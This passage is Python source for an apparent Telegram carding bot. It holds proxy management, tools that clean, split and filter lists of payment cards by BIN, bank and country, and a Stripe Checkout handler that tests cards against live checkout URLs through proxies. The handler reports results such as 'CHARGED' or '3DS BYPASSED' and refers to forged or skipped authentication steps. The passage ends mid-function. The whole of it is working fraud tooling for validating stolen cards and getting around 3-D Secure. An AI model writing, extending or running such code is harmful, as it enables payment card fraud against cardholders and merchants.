        f'{ui_kv("𝗧𝗼𝘁𝗮𝗹", total)}\n'
        f'{ui_kv("𝗔𝗹𝗶𝘃𝗲", alive)}\n'
        f'{ui_kv("𝗗𝗲𝗮𝗱", dead)}',
        parse_mode="HTML",
    )

async def rmproxy_handler(message: types.Message):
    """/rmproxy <proxy> | /rmproxy all — drop saved proxies (any input format)."""
    if not await _require_plan(message):
        return
    uid = message.from_user.id
    parts = (message.text or "").split(maxsplit=1)
    raw = parts[1].strip() if len(parts) > 1 else ""
    if not raw:
        await message.reply(
            f'{ui_head("𝗥𝗘𝗠𝗢𝗩𝗘 𝗣𝗥𝗢𝗫𝗬", E_BOLT)}\n\n'
            f'{ui_cmd("/rmproxy host:port", "no auth")}\n'
            f'{ui_cmd("/rmproxy host:port:user:pass", "with auth")}\n'
            f'{ui_cmd("/rmproxy http://host:port:user:pass", "scheme + auth")}\n'
            f'{ui_cmd("/rmproxy all", "clear the list")}\n\n'
            f'{ui_note("One per line to remove several at once")}',
            parse_mode="HTML",
        )
        return

    if raw.lower() == "all":
        await asyncio.to_thread(remove_user_proxy, uid, "all")
        await message.reply(
            f'{ui_head("𝗥𝗘𝗠𝗢𝗩𝗘 𝗣𝗥𝗢𝗫𝗬", E_OK)}\n\n'
            f'{ui_note("All proxies removed")}',
            parse_mode="HTML",
        )
        return

    wanted = list(dict.fromkeys(_parse_proxy_lines(raw)))
    if not wanted:
        await message.reply(
            f'{ui_head("𝗥𝗘𝗠𝗢𝗩𝗘 𝗣𝗥𝗢𝗫𝗬", E_FAIL)}\n\n'
            f'{ui_note("No valid proxies found")}\n\n'
            f'{ui_cmd("host:port", "no auth")}\n'
            f'{ui_cmd("host:port:user:pass", "with auth")}\n'
            f'{ui_cmd("http://host:port:user:pass", "scheme + auth")}\n'
            f'{ui_cmd("http://user:pass@host:port", "URL auth")}',
            parse_mode="HTML",
        )
        return

    saved = await asyncio.to_thread(get_user_proxies, uid)
    saved_by_canon = {}
    for p in saved:
        key = _canonical_proxy(p) or p.strip()
        saved_by_canon.setdefault(key, p)
    found = [saved_by_canon[p] for p in wanted if p in saved_by_canon]
    missing = [p for p in wanted if p not in saved_by_canon]

    if found:
        def _drop() -> None:
            for p in found:
                try:
                    remove_user_proxy(uid, p)
                except Exception:
                    pass

        await asyncio.to_thread(_drop)

    text = (
        f'{ui_head("𝗥𝗘𝗠𝗢𝗩𝗘 𝗣𝗥𝗢𝗫𝗬", E_OK if found else E_FAIL)}\n\n'
        f'{ui_kv("𝗥𝗲𝗺𝗼𝘃𝗲𝗱", len(found))}'
    )
    if found:
        text += "\n\n" + "\n".join(
            f"<code>{html.escape(p)}</code>" for p in found[:10])
        if len(found) > 10:
            text += f"\n{ui_note(f'+{len(found) - 10} more')}"
    if missing:
        text += f"\n\n{ui_note('Not in your list')}\n" + "\n".join(
            f"<code>{html.escape(p)}</code>" for p in missing[:10])
        if len(missing) > 10:
            text += f"\n{ui_note(f'+{len(missing) - 10} more')}"
    await message.reply(text, parse_mode="HTML")

# ── Spoiler Command ──────────────────────────────────────────────────────────

async def spoiler_handler(message: types.Message):
    if not await _require_plan(message):
        return
    uid = message.from_user.id
    args = (message.text or "").split(maxsplit=1)
    arg = args[1].strip().lower() if len(args) > 1 else ""

    if arg == "on":
        set_spoiler(uid, True)
        await message.reply(
            f"{ui_head('𝗦𝗣𝗢𝗜𝗟𝗘𝗥', E_OK)}\n\n"
            f"{ui_note('Spoiler mode enabled — cards and BINs are hidden')}",
            parse_mode="HTML",
        )
    elif arg == "off":
        set_spoiler(uid, False)
        await message.reply(
            f"{ui_head('𝗦𝗣𝗢𝗜𝗟𝗘𝗥', E_DOT_OFF)}\n\n"
            f"{ui_note('Spoiler mode disabled — details show normally')}",
            parse_mode="HTML",
        )
    else:
        current = "𝗢𝗡" if is_spoiler_enabled(uid) else "𝗢𝗙𝗙"
        await message.reply(
            f"{ui_head('𝗦𝗣𝗢𝗜𝗟𝗘𝗥', E_BOLT)}\n\n"
            f"{ui_kv('𝗦𝘁𝗮𝘁𝘂𝘀', current)}\n\n"
            f"{ui_cmd('/spoiler on', 'hide cards and BINs')}\n"
            f"{ui_cmd('/spoiler off', 'show details normally')}",
            parse_mode="HTML",
        )

# ── Scrapper toolkit (/clean, /split, /fbin, /fco, /fbank) ───────────────────

E_TRASH   = '<tg-emoji emoji-id="5258165702707125574">🗑</tg-emoji>'
E_TOTAL   = '<tg-emoji emoji-id="5296587908906511469">📊</tg-emoji>'
E_GREEN   = '<tg-emoji emoji-id="5260726538302660868">✅</tg-emoji>'

def _need_reply_file(message: types.Message) -> bool:
    return bool(
        message.reply_to_message
        and message.reply_to_message.document
        and (message.reply_to_message.document.file_name or "").endswith(".txt")
    )

async def _download_reply_text(message: types.Message) -> str:
    reply = message.reply_to_message
    if not reply or not reply.document:
        return ""
    try:
        fi = await message.bot.get_file(reply.document.file_id)
        raw = await message.bot.download_file(fi.file_path)
    except Exception:
        # Raw download errors embed …/bot<TOKEN>/… — never surface them.
        raise ValueError("File too large to read (Telegram bot download limit is 20MB)")
    data = raw.read() if hasattr(raw, "read") else b""
    return data.decode("utf-8", errors="ignore")

def _parse_cards_from_text(text: str) -> list[str]:
    cards = []
    for chunk in re.split(r"[\r\n,;]+", text or ""):
        c = _parse_card(chunk.strip())
        if c:
            cards.append(c)
    return cards

def _filter_expired_cards(cards: list[str]) -> tuple[list[str], int]:
    from datetime import datetime
    now = datetime.utcnow()
    live, exp = [], 0
    for c in cards:
        parts = c.split("|")
        if len(parts) < 3:
            live.append(c)
            continue
        try:
            mm = int(parts[1])
            yy = int(parts[2])
            if yy < 100:
                yy += 2000
            if yy < now.year or (yy == now.year and mm < now.month):
                exp += 1
            else:
                live.append(c)
        except (ValueError, IndexError):
            live.append(c)
    return live, exp

def _remove_duplicate_cards(cards: list[str]) -> tuple[list[str], int]:
    seen = set()
    unique = []
    for c in cards:
        key = c.split("|")[0]
        if key not in seen:
            seen.add(key)
            unique.append(c)
    return unique, len(cards) - len(unique)

def _user_tag(message: types.Message) -> str:
    if message.from_user.username:
        return f"@{message.from_user.username}"
    return html.escape(message.from_user.first_name or "User")

def _result_caption(
    title_a: str,
    title_b: str,
    message: types.Message,
    stats: list[tuple[str, str, str]],
    icon: str = None,
    footer_label: str = "𝗖𝗹𝗲𝗮𝗻𝗲𝗱 𝗯𝘆",
) -> str:
    done = icon if icon is not None else E_OK
    lines = [ui_head(f"{title_a} {title_b}", done), ""]
    # Row values arrive pre-escaped from the callers, so they are spliced into
    # <code> directly — ui_kv would escape them a second time. The per-row emoji
    # slot stays in the tuple but is not rendered: one icon per block, in the head.
    for _emoji, label, value in stats:
        lines.append(f"<b>{label}</b>{TAB}<code>{value}</code>")
    lines.append("")
    lines.append(ui_kv(footer_label, _user_tag(message), mono=False, emoji=E_SPARKLE))
    return "\n".join(lines)

async def _send_file_result(
    message: types.Message,
    status_msg: types.Message,
    cards: list[str],
    caption_html: str,
    prefix: str = "result",
):
    fname = f"@jsonchkbot_{prefix}.txt"
    path = os.path.join(tempfile.gettempdir(), fname)
    try:
        with open(path, "w", encoding="utf-8") as f:
            f.write("\n".join(cards))
        await status_msg.delete()
        await message.reply_document(
            types.InputFile(path), caption=caption_html, parse_mode="HTML"
        )
    finally:
        try:
            os.unlink(path)
        except OSError:
            pass

async def clean_handler(message: types.Message):
    if not await _require_plan(message):
        return
    if not _need_reply_file(message):
        await message.reply(
            f"{ui_head('𝗖𝗟𝗘𝗔𝗡', E_WARN)}\n\n"
            f"{ui_cmd('/clean', 'reply to a .txt file')}",
            parse_mode="HTML",
        )
        return
    status = await message.reply(
        f"{ui_head('𝗖𝗟𝗘𝗔𝗡𝗘𝗥', E_LOADING)}\n\n"
        f"{ui_note('Processing cards…')}",
        parse_mode="HTML",
    )
    try:
        raw = await _download_reply_text(message)
        cards = _parse_cards_from_text(raw)
        live, exp_count = _filter_expired_cards(cards)
        unique, dupes = _remove_duplicate_cards(live)
        if not unique:
            await status.edit_text(
                _result_caption(
                    "𝗖𝗟𝗘𝗔𝗡𝗘𝗥", "𝗥𝗘𝗦𝗨𝗟𝗧", message,
                    [
                        (E_TOTAL, "𝗣𝗮𝗿𝘀𝗲𝗱", str(len(cards))),
                        (E_FAIL, "𝗘𝘅𝗽𝗶𝗿𝗲𝗱", str(exp_count)),
                        (E_TRASH, "𝗗𝘂𝗽𝗲𝘀", str(dupes)),
                        (E_WARN, "𝗟𝗶𝘃𝗲", "0"),
                    ],
                    icon=E_FAIL,
                ),
                parse_mode="HTML",
            )
            return
        cap = _result_caption(
            "𝗖𝗟𝗘𝗔𝗡𝗘𝗥", "𝗥𝗘𝗦𝗨𝗟𝗧", message,
            [
                (E_STAR, "𝗧𝗼𝘁𝗮𝗹", str(len(cards))),
                (E_OK, "𝗟𝗶𝘃𝗲", str(len(unique))),
                (E_FAIL, "𝗘𝘅𝗽𝗶𝗿𝗲𝗱", str(exp_count)),
                (E_TRASH, "𝗗𝘂𝗽𝗲𝘀", str(dupes)),
                (E_BOLT, "𝗙𝗼𝗿𝗺𝗮𝘁", "cc|mm|yyyy|cvv"),
            ],
        )
        await _send_file_result(message, status, unique, cap, "cleaned")
    except Exception as e:
        await status.edit_text(
            f"{ui_head('𝗖𝗟𝗘𝗔𝗡', E_FAIL)}\n\n"
            f"{ui_kv('𝗘𝗿𝗿𝗼𝗿', f'<code>{html.escape(_safe_err(e))}</code>', mono=False)}",
            parse_mode="HTML",
        )

async def split_handler(message: types.Message):
    if not await _require_plan(message):
        return
    tokens = message.text.split()
    if len(tokens) < 2 or not tokens[1].isdigit():
        await message.reply(
            f"{ui_head('𝗦𝗣𝗟𝗜𝗧', E_WARN)}\n\n"
            f"{ui_cmd('/split 5', 'reply to a .txt file')}",
            parse_mode="HTML",
        )
        return
    if not _need_reply_file(message):
        await message.reply(
            f"{ui_head('𝗦𝗣𝗟𝗜𝗧', E_WARN)}\n\n"
            f"{ui_note('Reply to a .txt file with the cards')}",
            parse_mode="HTML",
        )
        return
    num_parts = int(tokens[1])
    if num_parts < 2 or num_parts > 2000:
        await message.reply(
            f"{ui_head('𝗦𝗣𝗟𝗜𝗧', E_WARN)}\n\n"
            f"{ui_note('Parts must be between <code>2</code> and <code>2000</code>')}",
            parse_mode="HTML",
        )
        return
    status = await message.reply(
        f"{ui_head('𝗦𝗣𝗟𝗜𝗧𝗧𝗘𝗥', E_LOADING)}\n\n"
        f"{ui_kv('𝗣𝗮𝗿𝘁𝘀', num_parts)}",
        parse_mode="HTML",
    )
    try:
        raw = await _download_reply_text(message)
        lines = [l.strip() for l in raw.splitlines() if l.strip()]
        if len(lines) < num_parts:
            await status.edit_text(
                f"{ui_head('𝗦𝗣𝗟𝗜𝗧', E_FAIL)}\n\n"
                f"{ui_note('File has fewer lines than the requested parts')}\n"
                f"{ui_kv('𝗟𝗶𝗻𝗲𝘀', len(lines))}\n"
                f"{ui_kv('𝗣𝗮𝗿𝘁𝘀', num_parts)}",
                parse_mode="HTML",
            )
            return
        chunk_size = math.ceil(len(lines) / num_parts)
        parts = [lines[i:i + chunk_size] for i in range(0, len(lines), chunk_size)]
        await status.delete()
        for idx, part in enumerate(parts, 1):
            cap = _result_caption(
                "𝗦𝗣𝗟𝗜𝗧𝗧𝗘𝗥", "𝗥𝗘𝗦𝗨𝗟𝗧", message,
                [
                    (E_BOLT, "𝗣𝗮𝗿𝘁", f"{idx}/{len(parts)}"),
                    (E_OK, "𝗟𝗶𝗻𝗲𝘀", str(len(part))),
                    (E_TOTAL, "𝗧𝗼𝘁𝗮𝗹", str(len(lines))),
                ],
                footer_label="𝗦𝗽𝗹𝗶𝘁 𝗯𝘆",
            )
            fname = f"@jsonchkbot_part{idx}.txt"
            path = os.path.join(tempfile.gettempdir(), fname)
            try:
                with open(path, "w", encoding="utf-8") as f:
                    f.write("\n".join(part))
                await message.reply_document(
                    types.InputFile(path), caption=cap, parse_mode="HTML"
                )
            finally:
                try:
                    os.unlink(path)
                except OSError:
                    pass
    except Exception as e:
        await message.reply(
            f"{ui_head('𝗦𝗣𝗟𝗜𝗧', E_FAIL)}\n\n"
            f"{ui_kv('𝗘𝗿𝗿𝗼𝗿', f'<code>{html.escape(_safe_err(e))}</code>', mono=False)}",
            parse_mode="HTML",
        )

async def fbin_handler(message: types.Message):
    if not await _require_plan(message):
        return
    tokens = message.text.split()
    if len(tokens) < 2 or not tokens[1].isdigit():
        await message.reply(
            f"{ui_head('𝗕𝗜𝗡 𝗙𝗜𝗟𝗧𝗘𝗥', E_WARN)}\n\n"
            f"{ui_cmd('/fbin 515462', 'reply to a .txt file')}",
            parse_mode="HTML",
        )
        return
    if not _need_reply_file(message):
        await message.reply(
            f"{ui_head('𝗕𝗜𝗡 𝗙𝗜𝗟𝗧𝗘𝗥', E_WARN)}\n\n"
            f"{ui_note('Reply to a .txt file with the cards')}",
            parse_mode="HTML",
        )
        return
    bp = tokens[1][:8]
    status = await message.reply(
        f"{ui_head('𝗕𝗜𝗡 𝗙𝗜𝗟𝗧𝗘𝗥', E_LOADING)}\n\n"
        f"{ui_kv('𝗕𝗜𝗡', bp)}",
        parse_mode="HTML",
    )
    try:
        raw = await _download_reply_text(message)
        cards = _parse_cards_from_text(raw)
        live, exp = _filter_expired_cards(cards)
        filtered = [c for c in live if c.split("|")[0].startswith(bp)]
        unique, dupes = _remove_duplicate_cards(filtered)
        if not unique:
            await status.edit_text(
                _result_caption(
                    "𝗕𝗜𝗡 𝗙𝗜𝗟𝗧𝗘𝗥", "𝗥𝗘𝗦𝗨𝗟𝗧", message,
                    [
                        (E_BOLT, "𝗕𝗜𝗡", bp),
                        (E_TOTAL, "𝗣𝗮𝗿𝘀𝗲𝗱", str(len(cards))),
                        (E_OK, "𝗟𝗶𝘃𝗲", str(len(live))),
                        (E_FAIL, "𝗘𝘅𝗽𝗶𝗿𝗲𝗱", str(exp)),
                        (E_WARN, "𝗙𝗼𝘂𝗻𝗱", "0"),
                    ],
                    icon=E_FAIL,
                    footer_label="𝗙𝗶𝗹𝘁𝗲𝗿𝗲𝗱 𝗯𝘆",
                ),
                parse_mode="HTML",
            )
            return
        cap = _result_caption(
            "𝗕𝗜𝗡 𝗙𝗜𝗟𝗧𝗘𝗥", "𝗥𝗘𝗦𝗨𝗟𝗧", message,
            [
                (E_BOLT, "𝗕𝗜𝗡", bp),
                (E_STAR, "𝗧𝗼𝘁𝗮𝗹", str(len(cards))),
                (E_OK, "𝗙𝗼𝘂𝗻𝗱", str(len(unique))),
                (E_TRASH, "𝗗𝘂𝗽𝗲𝘀", str(dupes)),
                (E_BOLT, "𝗙𝗼𝗿𝗺𝗮𝘁", "cc|mm|yyyy|cvv"),
            ],
            footer_label="𝗙𝗶𝗹𝘁𝗲𝗿𝗲𝗱 𝗯𝘆",
        )
        await _send_file_result(message, status, unique, cap, f"fbin_{bp}")
    except Exception as e:
        await status.edit_text(
            f"{ui_head('𝗕𝗜𝗡 𝗙𝗜𝗟𝗧𝗘𝗥', E_FAIL)}\n\n"
            f"{ui_kv('𝗘𝗿𝗿𝗼𝗿', f'<code>{html.escape(_safe_err(e))}</code>', mono=False)}",
            parse_mode="HTML",
        )

async def _filter_by_bin_field(message: types.Message, label: str, field: str, query: str):
    status = await message.reply(
        f"{ui_head('𝗙𝗜𝗟𝗧𝗘𝗥', E_LOADING)}\n\n"
        f"{ui_kv(label, query)}",
        parse_mode="HTML",
    )
    try:
        raw = await _download_reply_text(message)
        cards = _parse_cards_from_text(raw)
        live, exp = _filter_expired_cards(cards)
        filtered = []
        bin_cache: dict[str, dict] = {}
        for c in live:
            b6 = c.split("|")[0][:6]
            if b6 not in bin_cache:
                info = await lookup_bin_info(b6)
                bin_cache[b6] = info or {}
            d = bin_cache[b6]
            if not d:
                continue
            if field == "bank":
                val = (d.get("bank") or "").upper()
            else:
                val = (d.get("country") or d.get("emoji") or "").upper()
                cname = (d.get("country") or "").upper()
                if query.upper() in cname:
                    filtered.append(c)
                    continue
            if query.upper() in val:
                filtered.append(c)
        unique, dupes = _remove_duplicate_cards(filtered)
        if not unique:
            await status.edit_text(
                _result_caption(
                    "𝗙𝗜𝗟𝗧𝗘𝗥", label, message,
                    [
                        (E_BOLT, label, html.escape(query)),
                        (E_TOTAL, "𝗣𝗮𝗿𝘀𝗲𝗱", str(len(cards))),
                        (E_OK, "𝗟𝗶𝘃𝗲", str(len(live))),
                        (E_FAIL, "𝗘𝘅𝗽𝗶𝗿𝗲𝗱", str(exp)),
                        (E_WARN, "𝗙𝗼𝘂𝗻𝗱", "0"),
                    ],
                    icon=E_FAIL,
                    footer_label="𝗙𝗶𝗹𝘁𝗲𝗿𝗲𝗱 𝗯𝘆",
                ),
                parse_mode="HTML",
            )
            return
        cap = _result_caption(
            "𝗙𝗜𝗟𝗧𝗘𝗥", label, message,
            [
                (E_BOLT, label, html.escape(query)),
                (E_STAR, "𝗧𝗼𝘁𝗮𝗹", str(len(cards))),
                (E_OK, "𝗙𝗼𝘂𝗻𝗱", str(len(unique))),
                (E_TRASH, "𝗗𝘂𝗽𝗲𝘀", str(dupes)),
                (E_BOLT, "𝗙𝗼𝗿𝗺𝗮𝘁", "cc|mm|yyyy|cvv"),
            ],
            footer_label="𝗙𝗶𝗹𝘁𝗲𝗿𝗲𝗱 𝗯𝘆",
        )
        await _send_file_result(message, status, unique, cap, f"f{field}_{query}")
    except Exception as e:
        await status.edit_text(
            f"{ui_head('𝗙𝗜𝗟𝗧𝗘𝗥', E_FAIL)}\n\n"
            f"{ui_kv('𝗘𝗿𝗿𝗼𝗿', f'<code>{html.escape(_safe_err(e))}</code>', mono=False)}",
            parse_mode="HTML",
        )

_EU_COUNTRIES = {
    "AUSTRIA", "BELGIUM", "BULGARIA", "CROATIA", "CYPRUS", "CZECH REPUBLIC",
    "CZECHIA", "DENMARK", "ESTONIA", "FINLAND", "FRANCE", "GERMANY", "GREECE",
    "HUNGARY", "IRELAND", "ITALY", "LATVIA", "LITHUANIA", "LUXEMBOURG", "MALTA",
    "NETHERLANDS", "POLAND", "PORTUGAL", "ROMANIA", "SLOVAKIA", "SLOVENIA",
    "SPAIN", "SWEDEN",
}
_EU_ISO2 = {
    "AT", "BE", "BG", "HR", "CY", "CZ", "DK", "EE", "FI", "FR", "DE", "GR",
    "HU", "IE", "IT", "LV", "LT", "LU", "MT", "NL", "PL", "PT", "RO", "SK",
    "SI", "ES", "SE",
}

def _is_eu_bin(info: dict) -> bool:
    country = (info.get("country") or "").upper().strip()
    if country in _EU_COUNTRIES:
        return True
    emoji = (info.get("emoji") or "").upper().strip()
    if emoji in _EU_ISO2:
        return True
    return False

async def feu_handler(message: types.Message):
    if not await _require_plan(message):
        return
    if not _need_reply_file(message):
        await message.reply(
            f"{ui_head('𝗙𝗜𝗟𝗧𝗘𝗥 𝗘𝗨', E_WARN)}\n\n"
            f"{ui_note('Reply to a .txt file with the cards')}",
            parse_mode="HTML",
        )
        return
    status = await message.reply(
        f"{ui_head('𝗙𝗜𝗟𝗧𝗘𝗥 𝗘𝗨', E_LOADING)}\n\n"
        f"{ui_note('Parsing cards…')}",
        parse_mode="HTML",
    )
    try:
        raw = await _download_reply_text(message)
        cards = _parse_cards_from_text(raw)
        live, exp = _filter_expired_cards(cards)
        total = len(live)
        if not total:
            await status.edit_text(
                f"{ui_head('𝗙𝗜𝗟𝗧𝗘𝗥 𝗘𝗨', E_FAIL)}\n\n"
                f"{ui_note('No live cards in that file')}",
                parse_mode="HTML",
            )
            return
        filtered: list[str] = []
        eu_hits = 0
        bin_cache: dict[str, dict] = {}
        last_edit = 0
        for idx, c in enumerate(live, 1):
            b6 = c.split("|")[0][:6]
            if b6 not in bin_cache:
                info = await lookup_bin_info(b6)
                bin_cache[b6] = info or {}
            d = bin_cache[b6]
            if d and _is_eu_bin(d):
                eu_hits += 1
            else:
                filtered.append(c)
            if idx - last_edit >= 25 or idx == total:
                last_edit = idx
                try:
                    await status.edit_text(
                        f"{ui_head('𝗙𝗜𝗟𝗧𝗘𝗥 𝗘𝗨', E_LOADING)}\n\n"
                        f"{ui_kv('𝗦𝗰𝗮𝗻𝗻𝗲𝗱', f'{idx}/{total}')}\n"
                        f"{ui_kv('𝗘𝗨 𝗛𝗶𝘁𝘀', eu_hits)}\n"
                        f"{ui_kv('𝗞𝗲𝗽𝘁', len(filtered))}",
                        parse_mode="HTML",
                    )
                except Exception:
                    pass
        unique, dupes = _remove_duplicate_cards(filtered)
        if not unique:
            await status.edit_text(
                _result_caption(
                    "𝗙𝗜𝗟𝗧𝗘𝗥", "𝗘𝗨", message,
                    [
                        (E_TOTAL, "𝗧𝗼𝘁𝗮𝗹", str(total)),
                        (E_TRASH, "𝗘𝗨 𝗥𝗲𝗺𝗼𝘃𝗲𝗱", str(eu_hits)),
                        (E_WARN, "𝗡𝗼𝗻-𝗘𝗨", "0"),
                    ],
                    icon=E_FAIL,
                    footer_label="𝗙𝗶𝗹𝘁𝗲𝗿𝗲𝗱 𝗯𝘆",
                ),
                parse_mode="HTML",
            )
            return
        cap = _result_caption(
            "𝗙𝗜𝗟𝗧𝗘𝗥", "𝗘𝗨", message,
            [
                (E_STAR, "𝗧𝗼𝘁𝗮𝗹", str(total)),
                (E_OK, "𝗡𝗼𝗻-𝗘𝗨", str(len(unique))),
                (E_TRASH, "𝗘𝗨 𝗥𝗲𝗺𝗼𝘃𝗲𝗱", str(eu_hits)),
                (E_TRASH, "𝗗𝘂𝗽𝗲𝘀", str(dupes)),
                (E_BOLT, "𝗙𝗼𝗿𝗺𝗮𝘁", "cc|mm|yyyy|cvv"),
            ],
            footer_label="𝗙𝗶𝗹𝘁𝗲𝗿𝗲𝗱 𝗯𝘆",
        )
        await _send_file_result(message, status, unique, cap, "feu_nonEU")
    except Exception as e:
        await status.edit_text(
            f"{ui_head('𝗙𝗜𝗟𝗧𝗘𝗥 𝗘𝗨', E_FAIL)}\n\n"
            f"{ui_kv('𝗘𝗿𝗿𝗼𝗿', f'<code>{html.escape(_safe_err(e))}</code>', mono=False)}",
            parse_mode="HTML",
        )

async def fco_handler(message: types.Message):
    if not await _require_plan(message):
        return
    tokens = message.text.split()
    if len(tokens) < 2:
        await message.reply(
            f"{ui_head('𝗙𝗜𝗟𝗧𝗘𝗥 𝗖𝗢𝗨𝗡𝗧𝗥𝗬', E_WARN)}\n\n"
            f"{ui_cmd('/fco US', 'reply to a .txt file')}",
            parse_mode="HTML",
        )
        return
    if not _need_reply_file(message):
        await message.reply(
            f"{ui_head('𝗙𝗜𝗟𝗧𝗘𝗥 𝗖𝗢𝗨𝗡𝗧𝗥𝗬', E_WARN)}\n\n"
            f"{ui_note('Reply to a .txt file with the cards')}",
            parse_mode="HTML",
        )
        return
    await _filter_by_bin_field(message, "𝗖𝗢𝗨𝗡𝗧𝗥𝗬", "country", " ".join(tokens[1:]))

async def fbank_handler(message: types.Message):
    if not await _require_plan(message):
        return
    tokens = message.text.split()
    if len(tokens) < 2:
        await message.reply(
            f"{ui_head('𝗙𝗜𝗟𝗧𝗘𝗥 𝗕𝗔𝗡𝗞', E_WARN)}\n\n"
            f"{ui_cmd('/fbank Chase', 'reply to a .txt file')}",
            parse_mode="HTML",
        )
        return
    if not _need_reply_file(message):
        await message.reply(
            f"{ui_head('𝗙𝗜𝗟𝗧𝗘𝗥 𝗕𝗔𝗡𝗞', E_WARN)}\n\n"
            f"{ui_note('Reply to a .txt file with the cards')}",
            parse_mode="HTML",
        )
        return
    await _filter_by_bin_field(message, "𝗕𝗔𝗡𝗞", "bank", " ".join(tokens[1:]))


# ── Stripe Checkout /co Handler (nullpie_v1 template, co.py engine) ───────────

import co as _co  # E:\src\co.py — grab_session / charge / bypass_3ds_co / poll_pi_status

# /co diagnostics: each run writes a trace log + raw step dumps for that user,
# and the single-card result carries a compact ACS/gate hint on failure.
_CO_DIR = os.path.dirname(os.path.abspath(__file__))
_co._DEBUG = True

_CO_TITLE = f'<b>𝗚𝗮𝘁𝗲𝘄𝗮𝘆</b> {E_BOLT} <b>𝗦𝘁𝗿𝗶𝗽𝗲 𝗖𝗵𝗲𝗰𝗸𝗼𝘂𝘁</b>'
MAX_CO_CARDS = 10


def _co_format_amount(amount_minor, currency):
    try:
        amt = int(amount_minor) / 100
    except (TypeError, ValueError):
        return f"{amount_minor} {currency}"
    sym = "$" if currency == "USD" else ""
    return f"{sym}{amt:.2f} {currency}"


def _co_result_label(res_status: str, bypassed: bool) -> tuple[str, str]:
    if bypassed:
        suffix = {"charge": "CHARGED", "live": "LIVE"}.get(res_status, "DECLINED")
        return E_OK, f"3DS BYPASSED ({suffix})"
    if res_status == "charge":
        return E_OK, "CHARGED"
    if res_status == "live":
        return E_OK, "LIVE"
    if res_status == "timeout":
        return E_WARN, "TIMEOUT"
    if res_status == "error":
        return E_WARN, "ERROR"
    return E_FAIL, "DECLINED"


def _co_bin_lookup_sync(cc: str) -> dict:
    return asyncio.run(lookup_bin_info(cc))


def _co_bin_line(info):
    brand = info.get("brand") or info.get("scheme", "UNKNOWN")
    ctype = info.get("type", "UNKNOWN")
    level = info.get("level", "STANDARD")
    bank = info.get("bank", "Unknown")
    country = info.get("country", "Unknown")
    return f"{brand} {ctype} {level} — {bank} [{country}]"


def _co_trace_hint(log_path: str) -> str:
    """One-line summary of the last co.py chain (ACS / walk / validate / gate / complete)."""
    try:
        with open(log_path, "r", encoding="utf-8", errors="ignore") as f:
            lines = f.readlines()[-500:]
    except Exception:
        return ""
    acs = walk = val = gate = complete = ""
    for ln in lines:
        m = re.search(r"walk\.start acs='https?://([^'/]+)", ln)
        if m:
            acs = m.group(1)
        m = re.search(r"walk\.done outcome='([^']+)' via='([^']+)'", ln)
        if m:
            walk = f"{m.group(1)}({m.group(2)})"
        m = re.search(r"acs_validate\.answer status=(\d+) state='([^']*)' cres=(\w+)", ln)
        if m:
            val = f"{m.group(2) or m.group(1)}(cres={m.group(3)})"
        m = re.search(r"finish\.(gate_cancel_link|gate_cancel|gate_submit|reuse_answer|real_first|forged|skip_acs)", ln)
        if m:
            gate = m.group(1)
        m = re.search(r"challenge_complete\.answer status=(\d+) state='?([^'\s]*)", ln)
        if m:
            complete = m.group(2) or m.group(1)
    parts = []
    if acs:
        parts.append(f"acs={acs}")
    if walk:
        parts.append(f"walk={walk}")
    if val:
        parts.append(f"validate={val}")
    if gate:
        parts.append(f"gate={gate}")
    if complete:
        parts.append(f"complete={complete}")
    return " · ".join(parts)


async def co_handler(message: types.Message):
    if not await _require_plan(message):
        return
    if not await _gate_allowed(message, "co"):
        return

    bot_on = get_settings().get("bot_enabled", True)
    if not bot_on:
        await message.reply(
            f"{_CO_TITLE} {E_FAIL}\n{SEP}\n"
            f"➜ 𝗕𝗼𝘁 𝗶𝘀 𝗰𝘂𝗿𝗿𝗲𝗻𝘁𝗹𝘆 <b>𝗢𝗙𝗙</b> {E_WARN}",
            parse_mode="HTML",
        )
        return

    args_raw = message.text.split(maxsplit=1) if message.text else []
    body = args_raw[1].strip() if len(args_raw) > 1 else ""
    if not body:
        await message.reply(
            f'{_CO_TITLE} {E_WARN}\n{SEP}\n'
            f'➜ <code>/co url cc|mm|yy|cvv</code>\n'
            f'➜ 𝗼𝗿 reply to a card .txt with <code>/co url</code>',
            parse_mode="HTML",
        )
        return

    parts = re.split(r"[\s,]+", body, maxsplit=1)
    url = parts[0].strip()
    if "cs_live" not in url and "checkout.stripe.com" not in url:
        await message.reply(
            f"{_CO_TITLE} {E_FAIL}\n{SEP}\n"
            f"➜ 𝗜𝗻𝘃𝗮𝗹𝗶𝗱 𝗦𝘁𝗿𝗶𝗽𝗲 𝗖𝗵𝗲𝗰𝗸𝗼𝘂𝘁 𝗨𝗥𝗟",
            parse_mode="HTML",
        )
        return

    cards_raw = parts[1].strip() if len(parts) > 1 else ""
    if not cards_raw:
        cards_raw = await _read_reply_document_text(message)
    cards, truncated = extract_cards_from_text(cards_raw, limit=MAX_CO_CARDS)

    if not await _user_has_valid_proxy(message.from_user.id):
        await message.reply(
            f"{_CO_TITLE} {E_WARN}\n{SEP}\n"
            f"➜ 𝗔𝗱𝗱 𝗽𝗿𝗼𝘅𝘆 𝘄𝗶𝘁𝗵 <code>/proxy</code>",
            parse_mode="HTML",
        )
        return

    lock = _get_user_lock(message.from_user.id)
    if lock.locked():
        await message.reply(
            f"{_CO_TITLE} {E_WARN}\n{SEP}\n"
            f"➜ 𝗔 𝗰𝗵𝗲𝗰𝗸 𝗶𝘀 𝗮𝗹𝗿𝗲𝗮𝗱𝘆 𝗿𝘂𝗻𝗻𝗶𝗻𝗴. 𝗣𝗹𝗲𝗮𝘀𝗲 𝘄𝗮𝗶𝘁. {E_LOADING}",
            parse_mode="HTML",
        )
        return

    async with lock:
        await _co_run_checks(message, url, cards, truncated)


async def _co_run_checks(message: types.Message, url: str, cards: list[str], truncated: bool = False):
    uid = message.from_user.id
    # Per-user trace: overwritten at the start of each /co run (co.py reads the
    # globals live on every _dbg / _dump call).
    dbg_path = os.path.join(_CO_DIR, f"co_debug_{uid}.log")
    try:
        _co._DEBUG = True
        _co._DEBUG_LOG = dbg_path
        with open(dbg_path, "w", encoding="utf-8"):
            pass
        _co._DUMP = True
        _co._DUMP_DIR = os.path.join(_CO_DIR, f"co_dump_{uid}")
        _co._DUMP_N[0] = 0
        import shutil
        shutil.rmtree(_co._DUMP_DIR, ignore_errors=True)
    except Exception:
        pass
    proxy_raws = await _proxy_candidates_raw_async(uid)
    proxy_urls = [format_proxy(p) for p in proxy_raws if format_proxy(p)]
    proxy = proxy_urls[0] if proxy_urls else None

    status_msg = await message.reply(
        f"{_CO_TITLE} {E_LOADING}\n{SEP}\n\n"
